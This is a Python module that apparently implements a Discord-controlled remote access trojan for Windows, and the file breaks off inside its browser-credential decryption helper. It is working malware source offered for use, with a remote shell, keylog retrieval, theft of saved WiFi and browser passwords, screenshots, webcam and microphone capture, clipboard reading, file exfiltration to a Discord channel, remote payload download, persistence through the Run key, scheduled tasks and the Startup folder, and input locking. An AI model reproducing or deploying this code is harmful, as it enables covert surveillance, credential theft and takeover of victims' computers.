"""
command.py - every slash command of the bot. index.py calls register(bot).
Each command acts on the host this bot runs on.

Commands: ping sysinfo shell procs kill screen logs clear wifi browser
          download upload persist uninstall ip whoami env drives installed
          users startup battery net recent hostname vol lock sleep restart
          shutdown mic webcam dl clip wallpaper msgbox tts beep
"""
import asyncio
import base64
import csv
import ctypes
import getpass
import io
import json
import locale
import os
import re
import shutil
import socket
import sqlite3
import string
import subprocess
import sys
import time
import urllib.request
import uuid
import wave
import winreg
import winsound
from ctypes import wintypes
from datetime import datetime
from pathlib import Path

import discord
from discord import app_commands
from discord.ext import commands

APP_NAME = "SysHostBot"
BASE_DIR = Path(r"C:\ProgramData\SysHost")
LOG_FILE = BASE_DIR / "cache.dat"
DL_DIR = BASE_DIR / "dl"
XOR_KEY = bytes([0xAD, 0x1D, 0x4A, 0x7F, 0x2E, 0x91, 0xC3, 0x55])
CHUNK = 1800

_input_locked = False
_unlock_task = None
_msgbox_task = None   # held so the GC can't reap the MessageBox thread


# ===================== HELPERS =====================
async def reply(interaction: discord.Interaction, text: str, defer: bool = False):
    text = text or "(empty)"
    parts = [text[i:i + CHUNK] for i in range(0, len(text), CHUNK)]
    if defer and not interaction.response.is_done():
        await interaction.response.defer()
    for part in parts:
        if not interaction.response.is_done():
            await interaction.response.send_message(part)
        else:
            await interaction.followup.send(part)


async def reply_file(interaction: discord.Interaction, path: Path, caption: str = ""):
    try:
        if not interaction.response.is_done():
            await interaction.response.send_message(caption or None,
                                                    file=discord.File(str(path)))
        else:
            await interaction.followup.send(caption or None,
                                            file=discord.File(str(path)))
    except discord.HTTPException as e:
        await reply(interaction, f"upload failed: {e.status} {e.code} "
                                 f"(file may exceed the channel limit)")


def run_cmd(argv, timeout=20):
    """Run a program, return decoded stdout+stderr (OEM/UTF-8 tolerant)."""
    p = subprocess.run(argv, capture_output=True, timeout=timeout)
    raw = (p.stdout or b"") + (p.stderr or b"")
    raw = raw[:200000]
    for enc in ("utf-8", locale.getpreferredencoding(False), "cp1252"):
        try:
            return raw.decode(enc)
        except (UnicodeDecodeError, LookupError):
            continue
    return raw.decode("utf-8", errors="replace")


def lan_ip() -> str:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except OSError:
        try:
            return socket.gethostbyname(socket.gethostname())
        except OSError:
            return "?"
    finally:
        s.close()


def wan_ip(timeout=6) -> str:
    try:
        with urllib.request.urlopen("https://api.ipify.org", timeout=timeout) as r:
            return r.read().decode()
    except Exception:
        return "?"


def fetch_url(url: str, cap: int = 200 * 1024 * 1024) -> bytes:
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
    with urllib.request.urlopen(req, timeout=30) as r:
        body = bytearray()
        while True:
            chunk = r.read(65536)
            if not chunk:
                break
            body += chunk
            if len(body) > cap:
                raise RuntimeError("download exceeded 200MB")
        return bytes(body)


def ensure_base():
    BASE_DIR.mkdir(parents=True, exist_ok=True)


# SPI_SETDESKWALLPAPER accepts only bmp/jpg/png, and wallpaper links LIE about
# their type (.jpg that is really webp, dl.php?id=7 with no extension) - decide
# the extension from the BYTES.
_OK_WALL = (".jpg", ".jpeg", ".png", ".bmp")


def _sniff_image_ext(data: bytes) -> str:
    if data[:3] == b"\xff\xd8\xff":
        return ".jpg"
    if data[:8] == b"\x89PNG\r\n\x1a\n":
        return ".png"
    if data[:2] == b"BM":
        return ".bmp"
    if data[:4] == b"RIFF" and data[8:12] == b"WEBP":
        return ".webp"
    if data[:6] in (b"GIF87a", b"GIF89a"):
        return ".gif"
    return ""


def _transcode_png(src: Path) -> Path:
    """Re-encode anything Pillow can read to png (SPI takes jpg/png/bmp)."""
    from PIL import Image
    dst = BASE_DIR / "wall_tmp.png"
    with Image.open(src) as im:
        im.convert("RGB").save(dst)
    return dst


def _arm_unlock():
    global _unlock_task
    if _unlock_task and not _unlock_task.done():
        _unlock_task.cancel()
    _unlock_task = asyncio.create_task(_auto_unlock())


async def _auto_unlock():
    global _input_locked
    try:
        await asyncio.sleep(120)
    except asyncio.CancelledError:
        return
    if _input_locked:
        ctypes.windll.user32.BlockInput(False)
        _input_locked = False


# ===================== REGISTRATION =====================
def register(bot: commands.Bot):

    # ---------- liveness / recon ----------
    @bot.tree.command(name="ping", description="Liveness check")
    async def _ping(interaction: discord.Interaction):
        await reply(interaction, "pong - bot alive")

    @bot.tree.command(name="sysinfo", description="Host, user, OS, LAN + WAN IP")
    async def _sysinfo(interaction: discord.Interaction):
        import platform
        await interaction.response.defer()          # ack before any network I/O
        wan = await asyncio.to_thread(wan_ip)
        out = (f"host:  {platform.node()}\n"
               f"user:  {getpass.getuser()}\n"
               f"os:    Windows {platform.release()} (build {platform.version()})\n"
               f"lan:   {lan_ip()}\n"
               f"wan:   {wan}")
        await reply(interaction, out)

    @bot.tree.command(name="ip", description="LAN + WAN IP")
    async def _ip(interaction: discord.Interaction):
        await interaction.response.defer()
        lan, wan = await asyncio.to_thread(lambda: (lan_ip(), wan_ip()))
        await reply(interaction, f"lan: {lan}\nwan: {wan}")

    @bot.tree.command(name="whoami", description="User + elevation")
    async def _whoami(interaction: discord.Interaction):
        import platform
        elevated = bool(ctypes.windll.shell32.IsUserAnAdmin())
        await reply(interaction,
                    f"user:     {platform.node()}\\{getpass.getuser()}\n"
                    f"elevated: {'yes' if elevated else 'no'}")

    @bot.tree.command(name="hostname", description="Hostname only")
    async def _hostname(interaction: discord.Interaction):
        await reply(interaction, socket.gethostname())

    @bot.tree.command(name="env", description="Environment variables")
    async def _env(interaction: discord.Interaction):
        lines = [f"{k}={v}" for k, v in os.environ.items() if not k.startswith("=")]
        await reply(interaction, "\n".join(lines), defer=True)

    @bot.tree.command(name="drives", description="Volumes and free space")
    async def _drives(interaction: discord.Interaction):
        k32 = ctypes.windll.kernel32
        kinds = {2: "removable", 3: "fixed", 4: "remote", 5: "cdrom", 6: "ramdisk"}
        lines = []
        for letter in string.ascii_uppercase:
            root = f"{letter}:\\"
            if not os.path.exists(root):
                continue
            kind = kinds.get(k32.GetDriveTypeW(root), "other")
            try:
                t = shutil.disk_usage(root)
                sz = (f"{t.total / 2**30:.1f} GB total, "
                      f"{t.free / 2**30:.1f} GB free")
            except OSError:
                sz = "(space n/a)"
            lines.append(f"{root}  {kind}  {sz}")
        await reply(interaction, "\n".join(lines) or "(none)")

    @bot.tree.command(name="installed", description="Installed programs (registry)")
    async def _installed(interaction: discord.Interaction):
        seen = {}
        roots = [
            (winreg.HKEY_LOCAL_MACHINE, winreg.KEY_WOW64_64KEY),
            (winreg.HKEY_LOCAL_MACHINE, winreg.KEY_WOW64_32KEY),
            (winreg.HKEY_CURRENT_USER, 0),
        ]
        path = r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall"
        for root, wow in roots:
            try:
                key = winreg.OpenKey(root, path, 0, winreg.KEY_READ | wow)
            except OSError:
                continue
            i = 0
            while True:
                try:
                    sub = winreg.EnumKey(key, i)
                except OSError:
                    break
                i += 1
                try:
                    sk = winreg.OpenKey(key, sub)
                    name, _ = winreg.QueryValueEx(sk, "DisplayName")
                    winreg.CloseKey(sk)
                    if name:
                        seen[name] = True
                except OSError:
                    pass
            winreg.CloseKey(key)
        await reply(interaction, "\n".join(seen) or "(none found)", defer=True)

    @bot.tree.command(name="users", description="Local user accounts")
    async def _users(interaction: discord.Interaction):
        await interaction.response.defer()
        out = await asyncio.to_thread(run_cmd, ["net", "user"], 10)
        names = []
        for i, line in enumerate(out.splitlines()):
            line = line.strip()
            if i == 0 or not line:
                continue
            if set(line) <= {"-"} or "*" in line:
                continue
            if "completed" in line.lower() or "\\" in line:
                continue
            # net user wraps accounts into space-padded COLUMNS - one line can
            # carry several names. Split on 2+ spaces only: a single space may
            # legally appear inside a display name.
            names.extend(x for x in re.split(r"\s{2,}", line) if x)
        await reply(interaction, "\n".join(names) or out, defer=True)

    @bot.tree.command(name="startup", description="Startup entries")
    async def _startup(interaction: discord.Interaction):
        lines = []

        def run_key(root, title):
            lines.append(f"\n[{title}]")
            try:
                key = winreg.OpenKey(root,
                                     r"Software\Microsoft\Windows\CurrentVersion\Run",
                                     0, winreg.KEY_READ)
            except OSError:
                lines.append("(none)")
                return
            i = 0
            while True:
                try:
                    n, v, _ = winreg.EnumValue(key, i)
                except OSError:
                    break
                i += 1
                lines.append(f"{n} = {v}")
            winreg.CloseKey(key)

        run_key(winreg.HKEY_CURRENT_USER, "HKCU Run")
        run_key(winreg.HKEY_LOCAL_MACHINE, "HKLM Run")

        def folder(base, title):
            p = Path(base) / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup"
            lines.append(f"\n[{title}]")
            if p.is_dir():
                entries = [f.name for f in p.iterdir() if f.is_file()]
                lines.extend(entries or ["(empty)"])
            else:
                lines.append("(n/a)")

        folder(os.environ.get("APPDATA", ""), "Startup (user)")
        folder(os.environ.get("PROGRAMDATA", ""), "Startup (all users)")
        await reply(interaction, "\n".join(lines).strip(), defer=True)

    @bot.tree.command(name="battery", description="Battery state")
    async def _battery(interaction: discord.Interaction):
        class SYSTEM_POWER_STATUS(ctypes.Structure):
            _fields_ = [("ACLineStatus", wintypes.BYTE),
                        ("BatteryFlag", wintypes.BYTE),
                        ("BatteryLifePercent", wintypes.BYTE),
                        ("SystemStatusFlag", wintypes.BYTE),
                        ("BatteryLifeTime", wintypes.DWORD),
                        ("BatteryFullLifeTime", wintypes.DWORD)]
        sp = SYSTEM_POWER_STATUS()
        if not ctypes.windll.kernel32.GetSystemPowerStatus(ctypes.byref(sp)):
            await reply(interaction, "query failed")
            return
        ac = {1: "on", 0: "off"}.get(sp.ACLineStatus, "unknown")
        out = f"ac: {ac}"
        if sp.BatteryLifePercent == 255:
            out += "\nbattery: none/unknown"
        else:
            out += f"\nbattery: {sp.BatteryLifePercent}%"
            if sp.BatteryFlag & 8:
                out += " (charging)"
            if sp.BatteryFlag & 128:
                out += " (no battery)"
            if sp.BatteryLifeTime not in (0xFFFFFFFF, 0):
                out += f"\nremaining: {sp.BatteryLifeTime // 60} min"
        await reply(interaction, out)

    @bot.tree.command(name="net", description="Adapter info (ipconfig /all)")
    async def _net(interaction: discord.Interaction):
        await interaction.response.defer()
        out = await asyncio.to_thread(run_cmd, ["ipconfig", "/all"], 15)
        await reply(interaction, out)

    @bot.tree.command(name="recent", description="Recent items with dates")
    async def _recent(interaction: discord.Interaction):
        p = Path(os.environ.get("APPDATA", "")) / "Microsoft" / "Windows" / "Recent"
        if not p.is_dir():
            await reply(interaction, "(n/a)")
            return
        items = []
        for f in p.glob("*.lnk"):
            try:
                m = datetime.fromtimestamp(f.stat().st_mtime)
            except OSError:
                continue
            items.append((m, f.stem))
        items.sort(reverse=True)
        out = [f"{m:%Y-%m-%d}  {name}" for m, name in items[:50]]
        await reply(interaction, "\n".join(out) or "(empty)", defer=True)

    # ---------- shell / processes ----------
    @bot.tree.command(name="shell", description="Run a command (20s cap)")
    @app_commands.describe(cmd="command, e.g. ipconfig /all")
    async def _shell(interaction: discord.Interaction, cmd: str):
        await interaction.response.defer()
        try:
            # chcp 65001 makes cmd emit UTF-8 regardless of the OEM codepage
            p = await asyncio.to_thread(
                subprocess.run, f"chcp 65001>nul & {cmd}", shell=True,
                capture_output=True, timeout=20)
            raw = ((p.stdout or b"") + (p.stderr or b""))[:200000]
            text = raw.decode("utf-8", errors="replace")
        except subprocess.TimeoutExpired:
            text = "(timeout after 20s)"
        except Exception as e:
            text = f"error: {e}"
        await reply(interaction, text or "(no output)")

    @bot.tree.command(name="procs", description="Process list")
    async def _procs(interaction: discord.Interaction):
        await interaction.response.defer()
        try:
            p = await asyncio.to_thread(
                subprocess.run, ["tasklist", "/fo", "csv", "/nh"],
                capture_output=True, timeout=15)
            text = p.stdout.decode(locale.getpreferredencoding(False),
                                   errors="replace")
            lines = []
            for row in csv.reader(io.StringIO(text)):
                if len(row) >= 2:
                    lines.append(f"{row[1]:>7}  {row[0]}")
            out = "\n".join(lines) or "(none)"
        except Exception as e:
            out = f"error: {e}"
        await reply(interaction, out)

    @bot.tree.command(name="kill", description="Terminate by image name")
    @app_commands.describe(name="process image name, e.g. notepad.exe")
    async def _kill(interaction: discord.Interaction, name: str):
        await interaction.response.defer()
        try:
            chk = await asyncio.to_thread(
                subprocess.run, ["tasklist", "/fi", f"IMAGENAME eq {name}", "/nh"],
                capture_output=True, timeout=10)
            info = chk.stdout.decode(locale.getpreferredencoding(False),
                                     errors="replace").lower()
            if "no tasks" in info or name.lower() not in info:
                await reply(interaction, "not found")
                return
            await asyncio.to_thread(
                subprocess.run, ["taskkill", "/IM", name, "/F"],
                capture_output=True, timeout=10)
            await reply(interaction, "killed")
        except Exception as e:
            await reply(interaction, f"error: {e}")

    # ---------- surveillance ----------
    @bot.tree.command(name="screen", description="Screenshot now")
    async def _screen(interaction: discord.Interaction):
        await interaction.response.defer()
        try:
            from PIL import ImageGrab
            ensure_base()
            path = BASE_DIR / f"shot_{datetime.now():%Y%m%d_%H%M%S}.png"

            def grab():
                ImageGrab.grab(all_screens=True).save(path)

            await asyncio.to_thread(grab)   # multi-monitor grab blocks ~1s
            await reply_file(interaction, path, "screenshot")
            path.unlink(missing_ok=True)
        except Exception as e:
            await reply(interaction, f"screenshot failed: {e}")

    @bot.tree.command(name="logs", description="Dump the XOR keylog (tail)")
    async def _logs(interaction: discord.Interaction):
        await interaction.response.defer()
        try:
            raw = LOG_FILE.read_bytes() if LOG_FILE.exists() else b""
            if not raw:
                await reply(interaction, "(log empty)")
                return
            # writer keys byte at FILE OFFSET p with XOR_KEY[p % 8] - a tail
            # cut from the middle must resume the keystream at that offset
            # or everything after the first 8-byte cycle is mojibake
            start = max(0, len(raw) - 200000)
            data = raw[start:]
            plain = bytes(b ^ XOR_KEY[(start + i) % len(XOR_KEY)]
                          for i, b in enumerate(data))
            text = plain.decode("utf-8", errors="replace")
            if start:
                text = f"(tail 200KB from offset {start})\n" + text
            await reply(interaction, text)
        except Exception as e:
            await reply(interaction, f"error: {e}")

    @bot.tree.command(name="clear", description="Wipe the keylog")
    async def _clear(interaction: discord.Interaction):
        # TRUNCATE, never unlink: the agent holds cache.dat open with its
        # append handle. Deleting it either fails outright (old build, no
        # share-write) or, once the handle allows it, leaves the agent writing
        # into an orphaned file the next rotation can never move. Truncating
        # keeps the file identity; the agent re-syncs its write offset (the
        # XOR keystream phase) on the very next flush.
        try:
            ensure_base()
            with open(LOG_FILE, "wb"):
                pass
            # the agent creates the log FILE_ATTRIBUTE_HIDDEN - keep it hidden
            try:
                ctypes.windll.kernel32.SetFileAttributesW(str(LOG_FILE), 0x02)
            except Exception:
                pass
            await reply(interaction, "log cleared")
        except PermissionError:
            await reply(interaction,
                        "cache.dat is held by an OLD agent build without "
                        "share-write - deploy the new agent.exe or run "
                        "/clear when the agent is not running")
        except Exception as e:
            await reply(interaction, f"error: {e}")

    @bot.tree.command(name="wifi", description="Saved WiFi passwords")
    async def _wifi(interaction: discord.Interaction):
        await interaction.response.defer()

        def collect():
            # one netsh per profile x 15s timeout: N profiles could hold the
            # event loop for minutes - the whole sweep runs off-loop
            out = run_cmd(["netsh", "wlan", "show", "profiles"], timeout=15)
            profiles = []
            for line in out.splitlines():
                if line[:1].isspace() and " : " in line:
                    val = line.split(" : ", 1)[1].strip()
                    if val and val.lower() != "(null)":
                        profiles.append(val)
            if not profiles:
                return out or "(no saved wifi)"
            labels = ("key content", "schlüsselinhalt", "contenu de la clé",
                      "contenuto della chiave", "contenido de la clave")
            lines = []
            for prof in profiles:
                det = run_cmd(["netsh", "wlan", "show", "profile",
                               f"name={prof}", "key=clear"], timeout=15)
                pw = ""
                for dl in det.splitlines():
                    if " : " in dl:
                        lab, val = dl.split(" : ", 1)
                        if any(k in lab.strip().lower() for k in labels):
                            pw = val.strip()
                lines.append(f"{prof} : {pw or '(no key / open)'}")
            return "\n".join(lines)

        try:
            await reply(interaction, await asyncio.to_thread(collect))
        except Exception as e:
            await reply(interaction, f"error: {e}")

    @bot.tree.command(name="browser", description="Saved browser logins, decrypted")
    async def _browser(interaction: discord.Interaction):
        await interaction.response.defer()
        try:
            text = await asyncio.to_thread(_browser_creds)
            await reply(interaction, text)
        except ImportError:
            await reply(interaction, "missing dependency: pip install cryptography")
        except Exception as e:
            await reply(interaction, f"error: {e}")

    # ---------- files ----------
    @bot.tree.command(name="download", description="Upload a local file to the channel")
    @app_commands.describe(path="full path on this host")
    async def _download(interaction: discord.Interaction, path: str):
        p = Path(path)
        if not p.is_file():
            await reply(interaction, "file not found")
            return
        await reply_file(interaction, p, "file")

    @bot.tree.command(name="upload", description="How to push a file to this host")
    async def _upload(interaction: discord.Interaction):
        await reply(interaction,
                    f"attach a file to this channel - it lands in {DL_DIR}")

    @bot.tree.command(name="dl", description="Download a URL to a path")
    @app_commands.describe(url="http(s)://...", path="destination path")
    async def _dl(interaction: discord.Interaction, url: str, path: str):
        await interaction.response.defer()
        try:
            body = await asyncio.to_thread(fetch_url, url)
            dest = Path(path)
            if dest.parent and not dest.parent.exists():
                dest.parent.mkdir(parents=True, exist_ok=True)
            await asyncio.to_thread(dest.write_bytes, body)   # up to 200MB
            await reply(interaction, f"saved {len(body)} bytes -> {dest}")
        except Exception as e:
            await reply(interaction, f"download failed: {e}")

    @bot.tree.command(name="wallpaper", description="Set wallpaper from path or URL")
    @app_commands.describe(target="image path or http(s) URL")
    async def _wallpaper(interaction: discord.Interaction, target: str):
        await interaction.response.defer()
        try:
            path = target
            if "://" in target:
                body = await asyncio.to_thread(fetch_url, target, 50 * 1024 * 1024)
                # type from the BYTES first, URL suffix only as fallback
                ext = (_sniff_image_ext(body) or
                       Path(target.split("?", 1)[0]).suffix.lower())
                if ext in (".webp", ".gif"):
                    await reply(interaction,
                                "unsupported: webp/gif - Windows wallpaper "
                                "takes jpg/png/bmp only")
                    return
                if ext not in _OK_WALL:
                    await reply(interaction,
                                "unsupported image format - wallpaper needs "
                                "jpg/png/bmp")
                    return
                ensure_base()
                path = str(BASE_DIR / f"wall_tmp{ext}")
                await asyncio.to_thread(Path(path).write_bytes, body)
            if not Path(path).is_file():
                await reply(interaction, f"file not found: {path}")
                return
            if Path(path).suffix.lower() not in _OK_WALL:
                # gif/tiff/lying local extension -> transcode to png first,
                # SPI rejects anything else with a bare FALSE
                try:
                    dst = await asyncio.to_thread(_transcode_png, Path(path))
                    path = str(dst)
                except ImportError:
                    await reply(interaction,
                                "unsupported image format - install Pillow to "
                                "transcode (jpg/png/bmp only)")
                    return
                except Exception as e:
                    await reply(interaction, f"cannot decode image: {e}")
                    return
            ok = ctypes.windll.user32.SystemParametersInfoW(
                0x0014, 0, path, 0x0001 | 0x0002)   # SPI_SETDESKWALLPAPER
            await reply(interaction, "wallpaper set" if ok
                        else "SystemParametersInfo failed")
        except Exception as e:
            await reply(interaction, f"error: {e}")

    # ---------- persistence ----------
    def _self_bat() -> Path:
        ensure_base()
        script = Path(__file__).resolve().parent / "index.py"
        bat = BASE_DIR / "run.bat"
        bat.write_text(
            "@echo off\r\n"
            f'start "" "{sys.executable}" "{script}"\r\n',
            encoding="utf-8")
        return bat

    @bot.tree.command(name="persist", description="Re-apply persistence")
    async def _persist(interaction: discord.Interaction):
        await interaction.response.defer()
        applied = []

        def work():
            bat = _self_bat()
            key = winreg.CreateKeyEx(
                winreg.HKEY_CURRENT_USER,
                r"Software\Microsoft\Windows\CurrentVersion\Run",
                0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, APP_NAME, 0, winreg.REG_SZ, str(bat))
            winreg.CloseKey(key)
            applied.append("Run key")

            p = subprocess.run(
                ["schtasks", "/Create", "/F", "/SC", "ONLOGON",
                 "/TN", APP_NAME, "/TR", str(bat)],
                capture_output=True, timeout=15)
            if p.returncode != 0:   # a failed task silently means no persistence
                err = (p.stderr or p.stdout or b"").decode(
                    locale.getpreferredencoding(False), errors="replace").strip()
                raise RuntimeError(
                    f"schtasks exit {p.returncode}: {err or 'unknown'}")
            applied.append("ONLOGON task")

            startup = (Path(os.environ["APPDATA"]) / "Microsoft" / "Windows" /
                       "Start Menu" / "Programs" / "Startup" / f"{APP_NAME}.bat")
            shutil.copy2(bat, startup)
            applied.append("Startup bat")

        try:
            await asyncio.to_thread(work)
        except Exception as e:
            await reply(interaction, f"partial: {', '.join(applied)} ({e})")
            return
        await reply(interaction, "persistence applied: " + ", ".join(applied) +
                    " (service channel n/a - python has no native service entry)")

    @bot.tree.command(name="uninstall", description="Remove persistence")
    async def _uninstall(interaction: discord.Interaction):
        await interaction.response.defer()
        done = []

        def work():
            try:
                key = winreg.OpenKey(
                    winreg.HKEY_CURRENT_USER,
                    r"Software\Microsoft\Windows\CurrentVersion\Run",
                    0, winreg.KEY_SET_VALUE)
                try:
                    winreg.DeleteValue(key, APP_NAME)
                    done.append("Run key")
                except OSError:
                    pass
                winreg.CloseKey(key)
            except OSError:
                pass
            p = subprocess.run(["schtasks", "/Delete", "/F", "/TN", APP_NAME],
                               capture_output=True, timeout=15)
            # old code appended "ONLOGON task" unconditionally - a delete that
            # failed (task running / access denied) reported as removed
            if p.returncode == 0:
                done.append("ONLOGON task")
            else:
                done.append(f"ONLOGON task FAILED (exit {p.returncode})")
            for f in (
                Path(os.environ.get("APPDATA", "")) / "Microsoft" / "Windows" /
                "Start Menu" / "Programs" / "Startup" / f"{APP_NAME}.bat",
                BASE_DIR / "run.bat",
            ):
                try:
                    f.unlink(missing_ok=True)
                    done.append(f.name)
                except OSError:
                    pass

        try:
            await asyncio.to_thread(work)
        except Exception as e:
            await reply(interaction, f"error: {e}")
            return
        await reply(interaction, "removed: " + (", ".join(done) or "nothing found"))

    # ---------- audio / video ----------
    @bot.tree.command(name="vol", description="Volume / mute / play")
    @app_commands.describe(action="empty = report, 'mute' = toggle, "
                                  "'play' = test sound, 0-100 = set")
    async def _vol(interaction: discord.Interaction, action: str = ""):
        action = action.strip().lower()
        try:
            if action == "play":
                winsound.PlaySound("SystemAsterisk",
                                   winsound.SND_ALIAS | winsound.SND_ASYNC)
                await reply(interaction, "playing")
                return
            from comtypes import CLSCTX_ALL
            from pycaw.pycaw import AudioUtilities, IAudioEndpointVolume
            dev = AudioUtilities.GetSpeakers()
            iface = dev.Activate(IAudioEndpointVolume._iid_, CLSCTX_ALL, None)
            av = iface.QueryInterface(IAudioEndpointVolume)
            if not action:
                lvl = av.GetMasterVolumeLevelScalar()
                mute = av.GetMute()
                await reply(interaction,
                            f"volume: {round(lvl * 100)}%  mute: "
                            f"{'on' if mute else 'off'}")
            elif action == "mute":
                mute = av.GetMute()
                av.SetMute(0 if mute else 1, None)
                await reply(interaction, "unmuted" if mute else "muted")
            else:
                pct = max(0, min(100, int(action)))
                av.SetMasterVolumeLevelScalar(pct / 100.0, None)
                await reply(interaction, f"volume set to {pct}%")
        except ImportError:
            await reply(interaction,
                        "missing dependency: pip install pycaw comtypes")
        except Exception as e:
            await reply(interaction, f"error: {e}")

    @bot.tree.command(name="mic", description="Record mic to WAV (1-60s)")
    @app_commands.describe(seconds="recording length, default 5")
    async def _mic(interaction: discord.Interaction, seconds: int = 5):
        seconds = max(1, min(60, seconds))
        await interaction.response.defer()
        try:
            path = await asyncio.to_thread(_record_mic, seconds)
            await reply_file(interaction, path, f"mic {seconds}s")
            path.unlink(missing_ok=True)
        except ImportError:
            await reply(interaction,
                        "missing dependency: pip install sounddevice numpy")
        except Exception as e:
            await reply(interaction, f"mic capture failed: {e}")

    @bot.tree.command(name="webcam", description="Snap from the first camera")
    async def _webcam(interaction: discord.Interaction):
        await interaction.response.defer()
        try:
            path = await asyncio.to_thread(_webcam_snap)
            await reply_file(interaction, path, "webcam")
            path.unlink(missing_ok=True)
        except ImportError:
            await reply(interaction,
                        "missing dependency: pip install opencv-python-headless")
        except Exception as e:
            await reply(interaction, f"webcam failed: {e}")

    @bot.tree.command(name="tts", description="Speak text on the host")
    @app_commands.describe(text="what the speaker says")
    async def _tts(interaction: discord.Interaction, text: str):
        await interaction.response.defer()
        try:
            await asyncio.to_thread(_speak, text)
            await reply(interaction, "spoken")
        except ImportError:
            await reply(interaction, "missing dependency: pip install pyttsx3")
        except Exception as e:
            await reply(interaction, f"tts failed: {e}")

    @bot.tree.command(name="beep", description="Beep")
    async def _beep(interaction: discord.Interaction):
        winsound.Beep(880, 400)
        await reply(interaction, "beep")

    # ---------- clipboard / popup ----------
    @bot.tree.command(name="clip", description="Read clipboard once")
    async def _clip(interaction: discord.Interaction):
        def read():
            u32 = ctypes.windll.user32
            if not u32.OpenClipboard(None):
                return None
            try:
                h = u32.GetClipboardData(13)   # CF_UNICODETEXT
                if not h:
                    return ""
                ptr = ctypes.windll.kernel32.GlobalLock(h)
                if not ptr:
                    return ""
                try:
                    return ctypes.wstring_at(ptr)
                finally:
                    ctypes.windll.kernel32.GlobalUnlock(h)
            finally:
                u32.CloseClipboard()

        text = await asyncio.to_thread(read)
        if text is None:
            await reply(interaction, "clipboard busy")
        else:
            await reply(interaction, f"[CLIP]\n{text}" if text
                        else "[CLIP]\n(empty or non-text)")

    @bot.tree.command(name="msgbox", description="Popup on the host")
    @app_commands.describe(text="message body")
    async def _msgbox(interaction: discord.Interaction, text: str):
        def show():
            ctypes.windll.user32.MessageBoxW(
                None, text, APP_NAME,
                0x00000040 | 0x00001000 | 0x00040000)  # info | systemmodal | topmost

        global _msgbox_task
        _msgbox_task = asyncio.create_task(asyncio.to_thread(show))
        await reply(interaction, "msgbox shown")

    # ---------- system control ----------
    @bot.tree.command(name="lock", description="Workstation lock, or 'mouse' for input lock")
    @app_commands.describe(mode="'mouse'/'keyboard' blocks input for 120s; "
                                "empty = workstation lock")
    async def _lock(interaction: discord.Interaction, mode: str = ""):
        global _input_locked
        mode = mode.strip().lower()
        if mode in ("mouse", "keyboard", "kbd", "input"):
            if _input_locked:
                _arm_unlock()
                await reply(interaction,
                            "input lock extended - 120s more (/unlock releases)")
                return
            if ctypes.windll.user32.BlockInput(True):
                _input_locked = True
                _arm_unlock()
                await reply(interaction,
                            "mouse+keyboard locked - /unlock releases, "
                            "auto-release in 120s")
            else:
                await reply(interaction, "BlockInput failed - access denied")
        else:
            ctypes.windll.user32.LockWorkStation()
            await reply(interaction, "workstation locking")

    @bot.tree.command(name="unlock", description="Release the input lock")
    async def _unlock(interaction: discord.Interaction):
        global _input_locked
        if not _input_locked:
            await reply(interaction, "input was not locked")
            return
        ctypes.windll.user32.BlockInput(False)
        _input_locked = False
        if _unlock_task and not _unlock_task.done():
            _unlock_task.cancel()
        await reply(interaction, "input unlocked")

    @bot.tree.command(name="sleep", description="Suspend the machine")
    async def _sleep(interaction: discord.Interaction):
        ok = ctypes.windll.powrprof.SetSuspendState(0, 0, 0)
        await reply(interaction, "going to sleep" if ok
                    else "sleep failed (policy/hibernation)")

    @bot.tree.command(name="restart", description="Reboot in 5s")
    async def _restart(interaction: discord.Interaction):
        await interaction.response.defer()
        try:
            p = await asyncio.to_thread(
                subprocess.run, ["shutdown", "/r", "/t", "5"],
                capture_output=True, timeout=10)
            if p.returncode != 0:
                err = (p.stderr or p.stdout or b"").decode(
                    locale.getpreferredencoding(False), errors="replace").strip()
                await reply(interaction,
                            f"restart FAILED (exit {p.returncode}): "
                            f"{err or 'access denied - run elevated'}")
                return
            await reply(interaction, "restarting in 5s")
        except Exception as e:
            await reply(interaction, f"error: {e}")

    @bot.tree.command(name="shutdown", description="Power off in 5s")
    async def _shutdown(interaction: discord.Interaction):
        await interaction.response.defer()
        try:
            p = await asyncio.to_thread(
                subprocess.run, ["shutdown", "/s", "/t", "5"],
                capture_output=True, timeout=10)
            if p.returncode != 0:
                err = (p.stderr or p.stdout or b"").decode(
                    locale.getpreferredencoding(False), errors="replace").strip()
                await reply(interaction,
                            f"shutdown FAILED (exit {p.returncode}): "
                            f"{err or 'access denied - run elevated'}")
                return
            await reply(interaction, "shutting down in 5s")
        except Exception as e:
            await reply(interaction, f"error: {e}")


# ===================== HEAVY WORKERS (threads) =====================
def _record_mic(seconds: int) -> Path:
    import numpy as np
    import sounddevice as sd

    rec = rate = None
    for candidate in (16000, 44100):
        try:
            rec = sd.rec(int(seconds * candidate), samplerate=candidate,
                         channels=1, dtype="int16")
            sd.wait()
            rate = candidate
            break
        except Exception:
            rec = None
    if rec is None:
        raise RuntimeError("no audio input device")

    ensure_base()
    path = BASE_DIR / f"mic_{datetime.now():%Y%m%d_%H%M%S}.wav"
    with wave.open(str(path), "wb") as w:
        w.setnchannels(1)
        w.setsampwidth(2)
        w.setframerate(rate)
        w.writeframes(np.asarray(rec).tobytes())
    return path


def _webcam_snap() -> Path:
    import cv2

    cap = cv2.VideoCapture(0, cv2.CAP_DSHOW)
    if not cap.isOpened():
        cap = cv2.VideoCapture(0)
    if not cap.isOpened():
        raise RuntimeError("no camera")
    cap.set(cv2.CAP_PROP_FRAME_WIDTH, 1280)
    cap.set(cv2.CAP_PROP_FRAME_HEIGHT, 720)
    frame = None
    for _ in range(30):
        ok, frame = cap.read()
        if ok and frame is not None:
            break
        time.sleep(0.1)
    cap.release()
    if frame is None:
        raise RuntimeError("no frame from camera")

    ensure_base()
    path = BASE_DIR / f"webcam_{datetime.now():%Y%m%d_%H%M%S}.png"
    cv2.imwrite(str(path), frame)
    return path


def _speak(text: str):
    import pyttsx3
    engine = pyttsx3.init()
    engine.say(text)
    engine.runAndWait()


def _browser_creds() -> str:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM

    class DATA_BLOB(ctypes.Structure):
        _fields_ = [("cbData", wintypes.DWORD),
                    ("pbData", ctypes.POINTER(ctypes.c_byte))]

    def dpapi_decrypt(data: bytes) -> bytes:
        buf = ctypes.create_string_buffer(data, len(data))
